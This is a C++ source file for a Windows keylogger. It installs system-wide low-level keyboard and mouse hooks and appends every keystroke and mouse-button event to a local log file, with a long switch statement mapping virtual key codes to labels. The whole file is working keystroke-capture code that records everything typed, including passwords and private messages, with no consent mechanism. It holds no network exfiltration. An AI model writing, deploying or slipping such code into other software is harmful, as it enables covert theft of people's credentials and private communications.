#include "keylogger.h"

std::fstream logFile;
HHOOK keyboardHookHandle;
HHOOK mouseHookHandle;

void openKeyLogFile(std::string fileName){
    logFile = std::fstream(fileName, std::fstream::in | std::fstream::out | std::fstream::app);
}

void logKey(std::string keyInfo, BOOL Press){

#if DEBUG
    std::cout << "[" + keyInfo + ( Press==0 ? "-Up":"-Dn") + "]" << std::endl;
#endif

    logFile << "[" + keyInfo + (Press==0?"-Up":"-Dn") + "]";
}

void closeKeyLogFile(){
    logFile.close();
}

INT8 startKeylogger(std::string fileName, UINT8 logDevice){
        if (fileName.length() == 0){
#if DEBUG
            std::cout << "Filename not provided, changed to : " << DEFAULT_LOGGER_FILENAME << std::endl;
#endif
            fileName = DEFAULT_LOGGER_FILENAME;
        }
        openKeyLogFile(fileName);

        if (logDevice == ALL_KEYLOG || logDevice == KEYBOARD_KEYLOG)
        {
            keyboardHookHandle = SetWindowsHookEx( WH_KEYBOARD_LL,  LoggerKeyboardProc, NULL, 0);
            if (keyboardHookHandle == NULL )
            {
#if DEBUG
                std::cout << "Keyboard Hook Failed with NULL" << std::endl;
#endif
                return -1;
            } 
#if DEBUG
                std::cout << "Keyboard Hook Success" << std::endl;
#endif
        }
        if (logDevice == ALL_KEYLOG || logDevice == MOUSE_KEYLOG)
        {
            mouseHookHandle = SetWindowsHookEx(WH_MOUSE_LL, LoggerMouseProc, NULL, 0);
            if (mouseHookHandle == NULL )
            {
#if DEBUG
                std::cout << "Mouse Hook Failed with NULL" << std::endl;
#endif
                return -1;
            } 
#if DEBUG
        std::cout << "Mouse Hook Success" << std::endl;
#endif
        }
        
    MSG msg;
    BOOL bRet;

    while ((bRet = GetMessage(&msg, (HWND) NULL, 0, 0)) != 0) 
    {
        if (bRet == -1)
        {
            // handle the error and possibly exit
        }
        else
        { 
            TranslateMessage(&msg); 
            DispatchMessage(&msg); 
        } 
    }
    return 0;
}

void stopKeylogger(){
    WINBOOL keyRetVal = 1;
    WINBOOL mouseRetVal = 1;

    if (keyboardHookHandle != NULL)
    {
        keyRetVal = UnhookWindowsHookEx(keyboardHookHandle);
    }
    
    if (mouseHookHandle != NULL)
    {
       mouseRetVal = UnhookWindowsHookEx(mouseHookHandle);
    }

    closeKeyLogFile(); 
}

LRESULT CALLBACK LoggerKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam){
    
    bool pressed = 0;

    KBDLLHOOKSTRUCT* keyData;

    if (nCode == 0)  //check that the inout is a keystroke to be processed
    {
        keyData = (KBDLLHOOKSTRUCT*) lParam;

        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) //check keydown press event
        {
            pressed = 1;
        }
        #if DEBUG
            std::cout << "Keycode:   ";
            std::cout << keyData->vkCode << std::endl;
        #endif
        
        switch (keyData->vkCode)
        {
        case VK_LBUTTON :
            logKey("LMouse", pressed);
            break;      
        case VK_RBUTTON :
            logKey("RMouse", pressed);
            break;  
        case VK_CANCEL :
            logKey("Cancel", pressed);
            break;  
        case VK_MBUTTON:
            logKey("MidMouse", pressed);
            break;  
        case VK_XBUTTON1:
            logKey("XBut1", pressed);
            break;
        case VK_XBUTTON2:
            logKey("XBut2", pressed);
            break;
        case VK_ESCAPE:
            logKey("Esc", pressed);
            break;  
        case VK_BACK:
            logKey("BckSpc", pressed);
            break;        
        case VK_TAB:
            logKey("Tab", pressed);
            break;
        case VK_CLEAR:
            logKey("Clear", pressed);
            break;
        case VK_RETURN:
            logKey("Enter", pressed);
            break;
        case VK_PAUSE:
            logKey("Pause", pressed);
            break;              
        case VK_DELETE:
            logKey("Del", pressed);
            break;
        case VK_SPACE:
            logKey("SpcBar", pressed);
            break;
        case VK_EXECUTE:
            logKey("Exe", pressed);
        break;
        case VK_SHIFT:
        case VK_LSHIFT:
        case VK_RSHIFT:
            logKey("Shift", pressed);
            break;

        case VK_CONTROL:
        case VK_LCONTROL:
        case VK_RCONTROL:
            logKey("Ctrl", pressed);
            break;

        case VK_MENU:
        case VK_LMENU:
        case VK_RMENU:
            logKey("Alt", pressed);
            break;
        case VK_CAPITAL:
            logKey("CapsLck", pressed);
            break;  
        case VK_NUMLOCK:
            logKey("NumLck", pressed);
            break;
        case VK_SCROLL:
            logKey("ScrLck", pressed);
            break;
        case VK_LWIN:
        case VK_RWIN:
            logKey("Win", pressed);
            break;
        case VK_APPS:
            logKey("Apps", pressed);
            break;
        case VK_PRIOR:
            logKey("PgUp", pressed);
            break;
        case VK_NEXT:
            logKey("PgDwn", pressed);
            break;
        case VK_END:
            logKey("End", pressed);
            break;
        case VK_HOME:
            logKey("Home", pressed);
            break;
            
        case VK_LEFT:
            logKey("LftArrw", pressed);
            break;  
        case VK_RIGHT:
            logKey("RghtArrw", pressed);
            break;  
        case VK_UP:
            logKey("UpArrw", pressed);
            break;  
        case VK_DOWN:
            logKey("DwnArrw", pressed);
            break;

        case 0x30 :
            logKey("0", pressed);
            break;
        case 0x31 :
            logKey("1", pressed);
            break;
        case 0x32 :
            logKey("2", pressed);
            break;
        case 0x33 :
            logKey("3", pressed);
            break;
        case 0x34 :
            logKey("4", pressed);
            break;
        case 0x35 :
            logKey("5", pressed);
            break;
        case 0x36 :
            logKey("6", pressed);
            break;
        case 0x37 :
            logKey("7", pressed);
            break;
        case 0x38 :
            logKey("8", pressed);
            break;
        case 0x39 :
            logKey("9", pressed);
            break;
        case 0x41 :
            logKey("A", pressed);
            break;
        case 0x42 :
            logKey("B", pressed);
            break;
        case 0x43 :
            logKey("C", pressed);
            break;
        case 0x44 :
            logKey("D", pressed);
            break;
        case 0x45 :
            logKey("E", pressed);
            break;
        case 0x46 :
            logKey("F", pressed);
            break;
        case 0x47 :
            logKey("G", pressed);
            break;
        case 0x48 :
            logKey("H", pressed);
            break;
        case 0x49 :
            logKey("I", pressed);
            break;
        case 0x4A :
            logKey("J", pressed);
            break;
        case 0x4B :
            logKey("K", pressed);
            break;
        case 0x4C :
            logKey("L", pressed);
            break;
        case 0x4D :
            logKey("M", pressed);
            break;
        case 0x4E :
            logKey("N", pressed);
            break;
        case 0x4F :
            logKey("O", pressed);
            break;
        case 0x50 :
            logKey("P", pressed);
            break;
        case 0x51 :
            logKey("Q", pressed);
            break;
        case 0x52 :
            logKey("R", pressed);
            break;
        case 0x53 :
            logKey("S", pressed);
            break;
        case 0x54 :
            logKey("T", pressed);
            break;
        case 0x55 :
            logKey("U", pressed);
            break;
        case 0x56 :
            logKey("V", pressed);
            break;
        case 0x57 :
            logKey("W", pressed);
            break;
        case 0x58 :
            logKey("X", pressed);
            break;
        case 0x59 :
            logKey("Y", pressed);
            break;
        case 0x5A :
            logKey("Z", pressed);
            break;


        case VK_SLEEP:
            logKey("Sleep", pressed);
            break;
            
        case VK_NUMPAD0:
            logKey("NmPd0", pressed);
            break;
        case VK_NUMPAD1:
            logKey("NmPd1", pressed);
            break;
        case VK_NUMPAD2:
            logKey("NmPd2", pressed);
            break;
        case VK_NUMPAD3:
            logKey("NmPd3", pressed);
            break;
        case VK_NUMPAD4:
            logKey("NmPd4", pressed);
            break;
        case VK_NUMPAD5:
            logKey("NmPd5", pressed);
            break;
        case VK_NUMPAD6:
            logKey("NmPd6", pressed);
            break;
        case VK_NUMPAD7:
            logKey("NmPd7", pressed);
            break;
        case VK_NUMPAD8:
            logKey("NmPd8", pressed);
            break;
        case VK_NUMPAD9:
            logKey("NmPd9", pressed);
            break;
        case VK_MULTIPLY:
            logKey("NmpdMul", pressed);
            break;
        case VK_ADD:
            logKey("NmpdAdd", pressed);
            break;
        case VK_SEPARATOR:
            logKey("NmPdSep", pressed);
            break;
        case VK_SUBTRACT:
            logKey("NmpdSub", pressed);
            break;
        case VK_DECIMAL:
            logKey("NmPdDec", pressed);
            break;
        case VK_DIVIDE:
            logKey("NmpdDiv", pressed);
            break;


        case VK_OEM_1:
            logKey("Oem_1", pressed);
            break;
        case VK_OEM_2:
            logKey("Oem_2", pressed);
            break;
        case VK_OEM_3:
            logKey("Oem_3", pressed);
            break;
        case VK_OEM_4:
            logKey("Oem_4", pressed);
            break;
        case VK_OEM_5:
            logKey("Oem_5", pressed);
            break;
        case VK_OEM_6:
            logKey("Oem_6", pressed);
            break;
        case VK_OEM_7:
            logKey("Oem_7", pressed);
            break;
        case VK_OEM_8:
            logKey("Oem_8", pressed);
            break;

        case VK_OEM_PLUS:
            logKey("Oem_+", pressed);
            break;
        case VK_OEM_COMMA:
            logKey("Oem_,", pressed);
            break;
        case VK_OEM_MINUS:
            logKey("Oem_-", pressed);
            break;
        case VK_OEM_PERIOD:
            logKey("Oem_.", pressed);
            break;
        case 0xE0:
            logKey("ResxE0", pressed);
            break;
        case VK_OEM_AX:
            logKey("Oem_Ax", pressed);
            break;
        case VK_OEM_102:
            logKey("Oem_102", pressed);
            break;
        case VK_ICO_HELP:
            logKey("IcoHlp", pressed);
            break;
        case VK_ICO_00:
            logKey("Ico00", pressed);
            break;

        case VK_F1 : 
            logKey("F1", pressed);
            break;
        case VK_F2 : 
            logKey("F2", pressed);
            break;
        case VK_F3 : 
            logKey("F3", pressed);
            break;
        case VK_F4 : 
            logKey("F4", pressed);
            break;
        case VK_F5 : 
            logKey("F5", pressed);
            break;
        case VK_F6 : 
            logKey("F6", pressed);
            break;
        case VK_F7 : 
            logKey("F7", pressed);
            break;
        case VK_F8 : 
            logKey("F8", pressed);
            break;
        case VK_F9 : 
            logKey("F9", pressed);
            break;
        case VK_F10 : 
            logKey("F10", pressed);
            break;
        case VK_F11 : 
            logKey("F11", pressed);
            break;
        case VK_F12 : 
            logKey("F12", pressed);
            break;
        case VK_F13 : 
            logKey("F13", pressed);
            break;
        case VK_F14 : 
            logKey("F14", pressed);
            break;
        case VK_F15 : 
            logKey("F15", pressed);
            break;
        case VK_F16 : 
            logKey("F16", pressed);
            break;
        case VK_F17 : 
            logKey("F17", pressed);
            break;
        case VK_F18 : 
            logKey("F18", pressed);
            break;
        case VK_F19 : 
            logKey("F19", pressed);
            break;
        case VK_F20 : 
            logKey("F20", pressed);
            break;
        case VK_F21 : 
            logKey("F21", pressed);
            break;
        case VK_F22 : 
            logKey("F22", pressed);
            break;
        case VK_F23 : 
            logKey("F23", pressed);
            break;
        case VK_F24 : 
            logKey("F24", pressed);
            break;
        case VK_SELECT:
            logKey("Selct", pressed);
            break;
        case VK_PRINT:
            logKey("Prntr", pressed);
            break; 
        case VK_INSERT:
            logKey("Ins", pressed);
            break; 
        case VK_SNAPSHOT:
            logKey("PrtScrn", pressed);
            break; 
        case VK_HELP:
            logKey("Help", pressed);
            break;
            
        case VK_VOLUME_MUTE:
            logKey("VolMut", pressed);
            break;
        case VK_VOLUME_UP:
            logKey("VolUp", pressed);
            break;
        case VK_VOLUME_DOWN:
            logKey("VolDown", pressed);
            break;
        case VK_OEM_CLEAR:
            logKey("OemClr", pressed);
            break;
        case VK_OEM_COPY:
            logKey("OemCpy", pressed);
            break;

        default:
            break;
        }
    }
        
return CallNextHookEx(NULL, nCode, wParam, lParam);
}

LRESULT CALLBACK LoggerMouseProc(
   int    nCode,
   WPARAM wParam,
   LPARAM lParam
){
    MSLLHOOKSTRUCT * mouseData;

    if (nCode == 0)
    {
        mouseData = (MSLLHOOKSTRUCT*)lParam;
        
        switch (wParam)
        {
        case WM_MOUSEWHEEL:
#if DEBUG
            std::cout << "Scrolling :  ";
            std::cout << (INT16) (mouseData->mouseData >> 16 ) << std::endl;
#endif
            if (((INT16) (mouseData->mouseData >> 16 )) > (INT16)0)
                {
                logKey("MouseWhl", 0);
                } else {
                    logKey("MouseWhl", 1);
                }
            break;
        case  WM_LBUTTONDOWN:
            logKey("LMouse", 1);
            break;
        case WM_LBUTTONUP:
            logKey("LMouse", 0);
            break;
        case WM_MOUSEMOVE:
            break;

        case WM_RBUTTONDOWN :
            logKey("RMouse", 1);
            break;
        case WM_RBUTTONUP:
            logKey("RMouse", 0);
            break;

        case WM_XBUTTONDOWN:
        case WM_NCXBUTTONDOWN:
            logKey("XMouse", 1);
            break;
        case  WM_XBUTTONUP:
        case WM_NCXBUTTONUP:
            logKey("XMouse", 0);
            break;
        
        case WM_XBUTTONDBLCLK:
        case WM_NCXBUTTONDBLCLK:
            logKey("DblXMouse", 0);
            break;

            default:
            break;
        }
    }
    
    return CallNextHookEx(NULL,nCode,wParam, lParam);
}